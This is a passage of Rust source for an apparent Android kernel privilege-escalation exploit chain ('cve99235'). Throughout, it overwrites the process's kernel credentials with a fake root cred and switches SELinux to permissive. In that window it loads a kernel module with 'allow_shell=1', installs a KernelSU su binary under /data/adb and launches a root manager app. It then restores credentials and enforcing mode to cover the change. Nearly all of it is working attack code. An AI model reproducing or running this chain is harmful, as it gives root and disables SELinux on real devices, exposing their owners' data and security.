    /* ko-dynpatch companion module (e.g. ksuhook.ko) must be loaded inside
     * the same privileged/permissive window right after the main KO is live,
     * before creds and selinux_state are restored. */
    let companion = std::env::var("CVE99235_COMPANION").unwrap_or_default();
    if !companion.is_empty() {
        match OpenOptions::new().read(true).open(&companion) {
            Ok(cfd) => {
                let cparam = b"\0";
                let crc = unsafe {
                    syscall(
                        273,
                        cfd.as_raw_fd() as i64,
                        cparam.as_ptr() as i64,
                        0i64,
                    )
                };
                let cerr = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
                eprintln!("stage3b: companion {companion} rc={crc} errno={cerr}");
            }
            Err(e) => eprintln!("stage3b: companion open failed ({companion}): {e}"),
        }
    }

    /* ko-dynpatch contract step 6: stage the bundle's ksud at /data/adb/ksud
     * (the sucompat path opens KSUD_PATH while running as the caller).  Done
     * inside the same privileged/permissive window. */
    if let Ok(ksud_src) = std::env::var("CVE99235_KSUD") {
        if !ksud_src.is_empty() {
            match fs::copy(&ksud_src, "/data/adb/ksud") {
                Ok(_) => {
                    let _ = fs::set_permissions(
                        "/data/adb/ksud",
                        std::os::unix::fs::PermissionsExt::from_mode(0o755),
                    );
                    let cpath = b"/data/adb/ksud\0";
                    let cname = b"security.selinux\0";
                    let cval = b"u:object_r:ksu_file:s0\0";
                    let xrc = unsafe {
                        setxattr(
                            cpath.as_ptr() as *const i8,
                            cname.as_ptr() as *const i8,
                            cval.as_ptr(),
                            cval.len(),
                            0,
                        )
                    };
                    let _ = fs::create_dir_all("/data/adb/ksu/bin");
                    let _ = std::os::unix::fs::symlink("/data/adb/ksud", "/data/adb/ksu/bin/su");
                    let _ = std::os::unix::fs::symlink("/data/adb/ksud", "/data/adb/ksu/bin/ksud");
                    eprintln!("stage3b: staged ksud -> /data/adb/ksud chcon_rc={xrc}");
                }
                Err(e) => eprintln!("stage3b: ksud copy failed: {e}"),
            }
        }
    }

    /* Userspace stage (same root/permissive window): run ksud install,
     * feature sets and launch the manager so sucompat + manager are ready
     * once creds/SELinux are restored. Mirrors cve97935 ksu_userspace_stage. */
    if let Ok(ksud_src) = std::env::var("CVE99235_KSUD") {
        if !ksud_src.is_empty()
            && std::env::var("CVE99235_KSU_STAGE").map(|v| v != "0").unwrap_or(true)
        {
            let pkg = std::env::var("CVE99235_PKG")
                .ok()
                .filter(|s| !s.is_empty())
                .unwrap_or_else(|| "me.weishu.kernelsu".to_string());
            let st = std::process::Command::new("/data/adb/ksud")
                .arg("install")
                .status();
            eprintln!("stage3b: ksud install status={st:?}");
            for (k, v) in [
                ("su_compat", "1"),
                ("kernel_umount", "1"),
                ("selinux_hide", "0"),
                ("adb_root", "0"),
            ] {
                let fr = std::process::Command::new(&ksud_src)
                    .args(["feature", "set", k, v])
                    .status();
                eprintln!("stage3b: feature {k}={v} status={fr:?}");
            }
            let fsr = std::process::Command::new("/system/bin/sh")
                .arg("-c")
                .arg(format!(
                    "PATH=/system/bin:/system/xbin; cmd activity force-stop {pkg}"
                ))
                .status();
            eprintln!("stage3b: force-stop status={fsr:?}");
            let lcmd = format!(
                "PATH=/system/bin:/system/xbin; \
                 COMP=$(cmd package resolve-activity --brief -a android.intent.action.MAIN \
                 -c android.intent.category.LAUNCHER -p {pkg} 2>/dev/null | tail -1); \
                 case \"$COMP\" in \
                   {pkg}/*) OUT=$(cmd activity start-activity -n \"$COMP\" 2>&1); echo \"$OUT\"; \
                     case \"$OUT\" in *Error*|*\"does not exist\"*) \
                       monkey -p {pkg} -c android.intent.category.LAUNCHER 1;; esac;; \
                   *) monkey -p {pkg} -c android.intent.category.LAUNCHER 1;; \
                 esac"
            );
            let lr = std::process::Command::new("/system/bin/sh")
                .arg("-c")
                .arg(&lcmd)
                .status();
            eprintln!("stage3b: launch status={lr:?}");
        }
    }

    /* Restore real_cred, then cred (author's order). */
    if let Ok(rp) = do_prep(
        ctx,
        &old,
        "h2x",
        task + T_REAL_CRED,
        VKind::Fixed(old.ptr),
        false,
        maxwalk,
    ) {
        do_fire(&rp);
    }
    if let Ok(rp) = do_prep(
        ctx,
        &old,
        "h2y",
        task + T_CRED,
        VKind::Fixed(old.ptr),
        false,
        maxwalk,
    ) {
        do_fire(&rp);
    }
    let br = kr64(task + T_REAL_CRED).unwrap_or(0);
    let bc = kr64(task + T_CRED).unwrap_or(0);
    let ruid = unsafe { syscall(174) };

    /* Restore enforcing. */
    let vs = kr64(ctx.selinux()).unwrap_or(0);
    if let Ok(rp) = do_prep(
        ctx,
        &old,
        "h2r",
        ctx.selinux(),
        VKind::Fixed(vs | 1),
        false,
        maxwalk,
    ) {
        do_fire(&rp);
    }
    let afters = kr64(ctx.selinux()).unwrap_or(0);
    let enf_r = fs::read_to_string("/sys/fs/selinux/enforce").unwrap_or_default();
    let enf_r = enf_r.trim().to_string();
    let modules2 = fs::read_to_string("/proc/modules").unwrap_or_default();
    let live2 = modules2
        .lines()
        .any(|l| l.starts_with("kernelsu ") || l.starts_with("kernelsu_lkm "));

    wf(SYN, "!cc_99235");
    cleanup_start();
    drop(c);
    drop(b);
    drop(e);

    let wrote = if loader == "ksud" { live2 } else { rc == 0 };
    let creds_back = br == old.ptr && bc == old.ptr && ruid == 2000;
    let enf_back = (afters & 0xff) == 1 && enf_r == "1";
    let ok = wrote && live2 && creds_back && enf_back;
    println!(
        "STAGE3B={} rc={rc} errno={err} live={live2} cred_back=0x{br:x}/0x{bc:x} uid_back={ruid} enforce='{enf_r}'",
        if ok { "PASS" } else { "FAIL" }
    );
    std::process::exit(if ok { 0 } else { 1 });
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 2 {
        eprintln!("usage: cve99235 <slide_hex> [maxwalk]");
        std::process::exit(1);
    }
    let slide = u64::from_str_radix(args[1].trim_start_matches("0x"), 16).unwrap_or(0);
    let maxwalk = args
        .get(2)
        .and_then(|s| s.parse::<usize>().ok())
        .unwrap_or(400);
    let profile = match Profile::from_env() {
        Ok(Some(profile)) => {
            eprintln!("profile release={} path=env", profile.release);
            profile
        }
        Ok(None) => Profile::g142(),
        Err(e) => {
            eprintln!("99235 profile error: {e}; refusing before any kernel write");
            std::process::exit(78);
        }
    };
    let ctx = Ctx { slide, profile };
    if std::env::var("CVE99235_MODE").ok().as_deref() == Some("avcaddr") {
        let head = disp_hex("CVE99235_AVC_HEAD");
        let node = head.wrapping_sub(0x28);
        println!(
            "AVC_ADDR NODE=0x{:x} T1=0x{:x} T2=0x{:x}",
            node,
            node.wrapping_add(8),
            node.wrapping_add(0x10)
        );
        std::process::exit(0);
    }
    // The manager LKO path is an App-side choice (carve + ko_patch output).
    // Keep the historical fixed path as the default, but fail closed before
    // any kernel write when the file is missing: running the whole chain
    // without a module would otherwise end in an ambiguous exit 64.
    let page_mode = std::env::var("CVE99235_MODE").ok().as_deref() == Some("pagecache");
    let avc_mode = std::env::var("CVE99235_MODE").ok().as_deref() == Some("avcpatch");
    let w8_mode = std::env::var("CVE99235_MODE").ok().as_deref() == Some("w8");
    let stage0_mode = std::env::var("CVE99235_MODE").ok().as_deref() == Some("stage0");
    let stage1_mode = std::env::var("CVE99235_MODE").ok().as_deref() == Some("stage1");
    let read_mode = std::env::var("CVE99235_MODE").ok().as_deref() == Some("read");
    let stage2_mode = std::env::var("CVE99235_MODE").ok().as_deref() == Some("stage2");
    let stage3a_mode = std::env::var("CVE99235_MODE").ok().as_deref() == Some("stage3a");
    let stage3b_mode = std::env::var("CVE99235_MODE").ok().as_deref() == Some("stage3b");
    let ko_path = std::env::var("CVE99235_KO").unwrap_or_else(|_| KO.to_string());
    let kofd = if page_mode || avc_mode || w8_mode || stage0_mode || stage1_mode || read_mode || stage2_mode || stage3a_mode || stage3b_mode {
        None
    } else {
        match OpenOptions::new().read(true).open(&ko_path) {
            Ok(f) => Some(f),
            Err(e) => {
                eprintln!("KO open failed ({ko_path}): {e}; refusing before any kernel write");
                std::process::exit(70);
            }
        }
    };
    pin_cpu(6);
    eprintln!(
        "pid={} uid={} slide=0x{:x} GF=0x{:x} TE=0x{:x}",
        std::process::id(),
        unsafe { syscall(174) },
        slide,
        ctx.global(),
        ctx.te_reg()
    );

    if String::from_utf8_lossy(&rf(RSS)).contains("cc_99235") {
        eprintln!("leftover H2 present, refusing (hard reset to clean)");
        std::process::exit(9);
    }
    cleanup_start();
    if stage0_mode {
        run_stage0(&ctx);
    }
    if stage1_mode {
        run_stage1(&ctx, maxwalk);
    }
    if read_mode {
        run_read(&args[2..]);
    }
    if stage2_mode {
        run_stage2(&ctx, maxwalk);
    }
    if stage3a_mode {
        run_stage3a(&ctx, maxwalk);
    }
    if stage3b_mode {
        run_stage3b(&ctx, maxwalk);
    }
    if page_mode {
        run_pagecache(&ctx, maxwalk);
    }
    if avc_mode {
        run_avcpatch(&ctx, maxwalk);
    }
    if w8_mode {
        run_w8(&ctx, maxwalk);
    }
    let kofd = kofd.unwrap();

    let task = match find_task(&ctx, maxwalk) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("TASK WALK FAILED: {e}");
            std::process::exit(2);
        }
    };
    let old = match read_old_cred(&ctx, task) {
        Ok(o) => o,
        Err(e) => {
            eprintln!("old cred read failed: {e}");
            std::process::exit(2);
        }
    };
    eprintln!("kofd={:?} ko={}", Some(kofd.as_raw_fd()), ko_path);

    /* read ok_to_free_tracepoints (8-byte window, clear the bool byte) */
    let mut okt = [0u64; 9];
    for (i, x) in okt.iter_mut().enumerate() {
        *x = ctx.oktf() + i as u64;
    }
    let va = match kr_batch(&okt) {
        Ok(s) => {
            let mut v = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            eprintln!("ok_to_free=0x{v:x} -> 0x{:x}", v & !0xff);
            v & !0xff
        }
        Err(e) => {
            eprintln!("oktf read failed: {e}");
            std::process::exit(2);
        }
    };
    wf(SYN, "cc_99235 int val");

    /* A: ok_to_free_tracepoints = 0 */
    let a = match do_prep(
        &ctx,
        &old,
        "h2a",
        ctx.oktf(),
        VKind::Fixed(va),
        false,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("prep A failed: {e}");
            std::process::exit(3);
        }
    };
    do_fire(&a);

    /* E: selinux_state.enforcing = 0 (preserve neighbours) */
    {
        let mut sa = [0u64; 9];
        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.selinux() + i as u64;
        }
        let vs = match kr_batch(&sa) {
            Ok(s) => {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                v
            }
            Err(e) => {
                eprintln!("selinux read failed: {e}");
                std::process::exit(3);
            }
        };
        eprintln!("selinux_state=0x{vs:x} -> permissive");
        match do_prep(
            &ctx,
            &old,
            "h2e",
            ctx.selinux(),
            VKind::Fixed(vs & !0xff),
            false,
            maxwalk,
        ) {
            Ok(p) => do_fire(&p),
            Err(e) => {
                eprintln!("prep E failed: {e}");
                std::process::exit(3);
            }
        }
    }

    /* B: task->real_cred = fake cred */
    let b = match do_prep(
        &ctx,
        &old,
        "h2b",
        task + T_REAL_CRED,
        VKind::Cred,
        true,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("prep B failed: {e}");
            std::process::exit(3);
        }
    };
    let fake_cred = b.pay + CRED_OFF as u64;
    do_fire(&b);

    /* C: task->cred = fake cred */
    let c = match do_prep(
        &ctx,
        &old,
        "h2c",
        task + T_CRED,
        VKind::Fixed(fake_cred),
        false,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("prep C failed: {e}");
            std::process::exit(3);
        }
    };
    do_fire(&c);

    eprintln!(
        "uid={} euid={} (fake cred active)",
        unsafe { syscall(174) },
        unsafe { syscall(175) }
    );

    /* module load with the pre-opened fd */
    let param = b"allow_shell=1\0";
    let fail = unsafe { syscall(273, kofd.as_raw_fd() as i64, param.as_ptr() as i64, 0i64) };
    let err = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
    eprintln!("finit_module={fail} errno={err}");

    /* restore the original credentials (self-cleaning: no holder needed) */
    if let Ok(p) = do_prep(
        &ctx,
        &old,
        "h2x",
        task + T_REAL_CRED,
        VKind::Fixed(old.ptr),
        false,
        maxwalk,
    ) {
        do_fire(&p);
    }
    if let Ok(p) = do_prep(
        &ctx,
        &old,
        "h2y",
        task + T_CRED,
        VKind::Fixed(old.ptr),
        false,
        maxwalk,
    ) {
        do_fire(&p);
    }
    eprintln!("creds restored uid={}", unsafe { syscall(174) });

    /* R: restore selinux enforcing */
    {
        let mut sa = [0u64; 9];
        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.selinux() + i as u64;
        }
        let vs = kr_batch(&sa)
            .map(|s| {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                v
            })
            .unwrap_or(0);
        eprintln!("pre-restore selinux_state=0x{vs:x}");
        if let Ok(p) = do_prep(
            &ctx,
            &old,
            "h2r",
            ctx.selinux(),
            VKind::Fixed(vs | 1),
            false,
            maxwalk,
        ) {
            do_fire(&p);
        }
    }
    wf(SYN, "!cc_99235");
    wf(SYN, "!hbv");
    unsafe {
        _exit(64 + if fail == 0 { 0 } else { err & 0x3f });
    }
}
